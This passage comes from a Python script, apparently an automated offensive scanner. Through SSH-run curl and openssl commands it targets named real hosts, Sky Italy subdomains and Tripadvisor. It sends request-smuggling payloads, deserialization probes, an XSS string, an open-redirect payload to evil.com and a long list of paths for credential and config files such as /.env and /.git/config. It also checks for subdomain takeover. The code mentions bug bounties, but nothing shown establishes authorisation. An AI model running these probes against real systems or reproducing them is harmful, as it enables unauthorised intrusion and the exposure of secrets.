    ("https://auth.sky.it/oauth/authorize", "auth.sky.it oauth"),
    ("https://abbonamento.sky.it/", "abbonamento.sky.it"),
    ("https://www.tripadvisor.com/", "tripadvisor.com"),
]

for url, name in csrf_targets:
    r = ssh_cmd(
        f"curl -sk '{url}' 2>/dev/null | "
        f"grep -oiE '(csrf|_token|xsrf|anti.?forgery|__RequestVerificationToken|"
        f"authenticity_token|_csrf_token)[^=]*=[^\"\\x27 ]+' | head -5",
        timeout=15
    )
    if r and "[ERROR]" not in r and len(r) > 3:
        print(f"  [*] {name}: CSRF protection found — {r[:100]}")
    else:
        # Check forms without CSRF tokens
        r2 = ssh_cmd(
            f"curl -sk '{url}' 2>/dev/null | "
            f"grep -iE '<form' | head -3",
            timeout=10
        )
        if r2 and "form" in r2.lower():
            print(f"  [!] {name}: Forms found but NO CSRF token detected!")
            # Check if cookies have SameSite
            r3 = ssh_cmd(
                f"curl -sk -D- -o /dev/null '{url}' 2>/dev/null | "
                f"grep -i 'set-cookie' | head -5",
                timeout=10
            )
            if r3 and "samesite" not in r3.lower():
                print(f"    [!] No SameSite cookie attribute: {r3[:150]}")
        else:
            print(f"  [*] {name}: No forms found / SPA")

# ============================================================
# BONUS: Insecure Deserialization
# ============================================================
banner("B1", "INSECURE DESERIALIZATION")

# Java deserialization payloads (serialized objects markers)
deser_targets = [
    "https://auth.sky.it/oauth/token",
    "https://agenda.apid.sky.it/api/events",
    "https://adsmanager.sky.it/",
    "https://service.platform.tripadvisor.com/",
]

for url in deser_targets:
    # Test Java serialization
    r = ssh_cmd(
        f"curl -sk -X POST -H 'Content-Type: application/x-java-serialized-object' "
        f"-d 'ACED0005' '{url}' 2>/dev/null | head -c 500",
        timeout=10
    )
    if r and "deseriali" in r.lower():
        domain = url.split("/")[2]
        log_finding(domain, "insecure_deserialization", "CRITICAL",
                   f"Java deserialization endpoint detected!", r[:200])
    
    # Test Python pickle
    r = ssh_cmd(
        f"curl -sk -X POST -H 'Content-Type: application/octet-stream' "
        f"-d '\\x80\\x04\\x95' '{url}' 2>/dev/null | head -c 500",
        timeout=10
    )
    if r and ("pickle" in r.lower() or "unpickl" in r.lower()):
        domain = url.split("/")[2]
        log_finding(domain, "insecure_deserialization_python", "CRITICAL",
                   f"Python pickle deserialization detected!", r[:200])

    print(f"  [*] Deserialization tested: {url.split('/')[2]}")

# ============================================================
# BONUS: HTTP Request Smuggling
# ============================================================
banner("B2", "HTTP REQUEST SMUGGLING")

smuggle_targets = [
    "www.sky.it",
    "auth.sky.it",
    "www.tripadvisor.com",
]

for target in smuggle_targets:
    # CL.TE smuggling test
    r = ssh_cmd(
        f"printf 'POST / HTTP/1.1\\r\\nHost: {target}\\r\\n"
        f"Content-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n"
        f"0\\r\\n\\r\\nX' | "
        f"timeout 10 openssl s_client -connect {target}:443 -quiet 2>/dev/null | head -5",
        timeout=15
    )
    if r:
        print(f"  [*] CL.TE on {target}: {r[:100]}")

    # TE.CL smuggling test
    r = ssh_cmd(
        f"printf 'POST / HTTP/1.1\\r\\nHost: {target}\\r\\n"
        f"Content-Length: 3\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n"
        f"8\\r\\nSMUGGLED\\r\\n0\\r\\n\\r\\n' | "
        f"timeout 10 openssl s_client -connect {target}:443 -quiet 2>/dev/null | head -5",
        timeout=15
    )
    if r:
        print(f"  [*] TE.CL on {target}: {r[:100]}")

# ============================================================
# BONUS: Subdomain Takeover Check
# ============================================================
banner("B3", "SUBDOMAIN TAKEOVER — Deep Check")

takeover_candidates = [
    "store.sky.it",
    "static.sky.it", 
    "cdn.sky.it",
    "staging.sky.it",
    "dev.sky.it",
    "test.sky.it",
    "beta.sky.it",
    "api-staging.sky.it",
    "m.sky.it",
]

for domain in takeover_candidates:
    r = ssh_cmd(
        f"dig +short CNAME {domain} 2>/dev/null | head -3",
        timeout=10
    )
    if r and "[ERROR]" not in r and len(r) > 3:
        cname = r.strip()
        # Check if CNAME target is dangling
        r2 = ssh_cmd(f"dig +short {cname} 2>/dev/null", timeout=10)
        r3 = ssh_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}}' 'https://{domain}/' 2>/dev/null",
            timeout=10
        )
        print(f"  {domain} -> {cname} (resolves: {'yes' if r2 else 'NO!'}, http: {r3})")
        
        if not r2 or r3 in ("000", ""):
            log_finding(domain, "subdomain_takeover", "HIGH",
                       f"Dangling CNAME: {domain} -> {cname} (not resolving!)")
    else:
        r4 = ssh_cmd(f"dig +short A {domain} 2>/dev/null", timeout=10)
        if not r4:
            print(f"  {domain}: NXDOMAIN — potential takeover if DNS can be claimed")

# ============================================================
# BONUS: Information Disclosure (debug endpoints, stack traces, etc.)
# ============================================================
banner("B4", "INFORMATION DISCLOSURE — Debug/Admin/Config Endpoints")

info_paths = [
    "/.env", "/.git/config", "/.git/HEAD", "/.svn/entries",
    "/.DS_Store", "/web.config", "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/server-status", "/server-info", "/.htaccess", "/.htpasswd",
    "/phpinfo.php", "/info.php", "/test.php", "/debug",
    "/api/debug", "/api/info", "/api/health", "/api/version",
    "/actuator", "/actuator/health", "/actuator/env", "/actuator/beans",
    "/actuator/configprops", "/actuator/mappings", "/actuator/trace",
    "/swagger", "/swagger-ui.html", "/swagger/v1/swagger.json",
    "/api-docs", "/v2/api-docs", "/v3/api-docs",
    "/graphql", "/graphiql", "/altair", "/playground",
    "/__debug__", "/debug/vars", "/debug/pprof",
    "/adminer.php", "/phpmyadmin", "/wp-config.php.bak",
    "/.well-known/security.txt", "/robots.txt",
    "/trace", "/metrics", "/health", "/status",
    "/elmah.axd", "/error_log", "/errors.log",
    "/console", "/jmx-console", "/manager/html",
    "/_cat/indices", "/_cluster/health", # Elasticsearch
    "/solr/admin", "/jenkins", "/nagios",
]

sky_info_targets = ["www.sky.it", "auth.sky.it", "skygo.sky.it", 
                    "abbonamento.sky.it", "agenda.apid.sky.it",
                    "advertisingmanager.sky.it", "adsmanager.sky.it",
                    "agentinterface.sky.it"]

print("  [*] Scanning Sky Italy subdomains for info disclosure...")
for domain in sky_info_targets:
    for path in info_paths:
        r = ssh_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' "
            f"'https://{domain}{path}' 2>/dev/null",
            timeout=8
        )
        if "[ERROR]" in r:
            continue
        parts = r.split()
        code = parts[0] if parts else "?"
        size = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
        
        if code == "200" and size > 50:
            # Verify it's not a generic page
            r2 = ssh_cmd(
                f"curl -sk 'https://{domain}{path}' 2>/dev/null | head -c 1000",
                timeout=10
            )
            # Check for actual sensitive content
            sensitive_markers = [
                "root:x:", "DB_PASSWORD", "DB_HOST", "SECRET_KEY",
                "ref: refs/", "[core]", "[remote", "swagger", 
                "api-docs", "phpinfo", "actuator", "graphiql",
                "playground", "elmah", "server-status", "Apache",
                "{\"status\"", "beans", "mappings", "configprops",
            ]
            for marker in sensitive_markers:
                if marker.lower() in r2.lower():
                    log_finding(domain, "info_disclosure", "MEDIUM",
                               f"Sensitive endpoint exposed: {path} ({marker})",
                               r2[:200])
                    print(f"    [!!] {domain}{path} -> {code} {size}B — {marker}")
                    break
    print(f"  [*] Info scan done: {domain}")

# Do the same for Tripadvisor but focused
print("  [*] Scanning Tripadvisor for info disclosure...")
ta_info_targets = ["www.tripadvisor.com", "service.platform.tripadvisor.com"]
ta_info_paths = [
    "/robots.txt", "/.well-known/security.txt", "/graphql", "/graphiql",
    "/api-docs", "/swagger", "/health", "/status", "/metrics",
    "/api/health", "/api/version", "/api/info", "/debug",
    "/actuator", "/actuator/health",
]

for domain in ta_info_targets:
    for path in ta_info_paths:
        r = ssh_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' "
            f"'https://{domain}{path}' 2>/dev/null",
            timeout=8
        )
        if "[ERROR]" in r:
            continue
        parts = r.split()
        code = parts[0] if parts else "?"
        size = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
        
        if code == "200" and size > 50:
            r2 = ssh_cmd(f"curl -sk 'https://{domain}{path}' 2>/dev/null | head -c 1000", timeout=10)
            print(f"    {domain}{path} -> {code} {size}B: {r2[:120]}")

# ============================================================
# BONUS: Parameter Pollution
# ============================================================
banner("B5", "HTTP PARAMETER POLLUTION")

hpp_tests = [
    ("https://auth.sky.it/oauth/authorize?response_type=code&client_id=test&redirect_uri=https://sky.it&redirect_uri=https://evil.com",
     "auth.sky.it double redirect_uri"),
    ("https://www.tripadvisor.com/Search?q=test&q=<script>alert(1)</script>",
     "tripadvisor double q param"),
]

for url, desc in hpp_tests:
    r = ssh_cmd(
        f"curl -sk -D- -o /dev/null '{url}' 2>/dev/null | head -10",
        timeout=15
    )
    if r:
        print(f"  [*] {desc}: {r[:150]}")
        if "evil.com" in r:
            log_finding(url.split("/")[2], "hpp_redirect", "MEDIUM",
                       "HPP allows redirect override", r[:200])

# ============================================================
# Final Nuclei Check  
# ============================================================
banner("FINAL", "NUCLEI RESULTS CHECK")

r = ssh_cmd("cat /tmp/nuclei_results.txt 2>/dev/null", timeout=15)
if r and "[ERROR]" not in r and len(r) > 5:
    print(f"  NUCLEI FOUND RESULTS:\n{r}")
    for line in r.split("\n"):
        if line.strip():
            sev = "HIGH" if "critical" in line.lower() or "high" in line.lower() else "MEDIUM"
            log_finding("nuclei", f"nuclei_{sev.lower()}", sev, line)
else:
    r2 = ssh_cmd("ps aux | grep nuclei | grep -v grep | wc -l", timeout=10)
    print(f"  Nuclei processes: {r2}")
    if r2 and r2.strip() == "0":
        print("  Nuclei finished — no findings")
    else:
        print("  Nuclei still running...")

# ============================================================
# GRAND SUMMARY
# ============================================================
print("\n" + "=" * 65)
print("  OWASP TOP 10+ FULL SCAN — GRAND SUMMARY")
print("=" * 65)

if FINDINGS:
    by_severity = {"CRITICAL": [], "HIGH": [], "MEDIUM": [], "LOW": [], "INFO": []}
    for f in FINDINGS:
        by_severity.get(f["severity"], by_severity["INFO"]).append(f)
    
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        if by_severity[sev]:
            print(f"\n  [{sev}] — {len(by_severity[sev])} findings:")
            for i, f in enumerate(by_severity[sev], 1):
                print(f"    {i}. {f['type']} on {f['target']}")
                print(f"       {f['detail'][:200]}")
else:
    print("\n  No confirmed bounty-worthy findings from automated testing.")

print(f"\n  Total findings: {len(FINDINGS)}")
print(f"  Tests performed: SQLi, XSS, SSRF, LFI, RCE, SSTI, XXE, IDOR,")
print(f"                   JWT bypass, CSRF, Deserialization, Request Smuggling,")
print(f"                   Subdomain Takeover, Info Disclosure, HPP, Nuclei")
print("=" * 65)

# Save findings to JSON
with open("/tmp/owasp_findings.json", "w") as fp:
    json.dump(FINDINGS, fp, indent=2)
print(f"\nFindings saved to /tmp/owasp_findings.json")
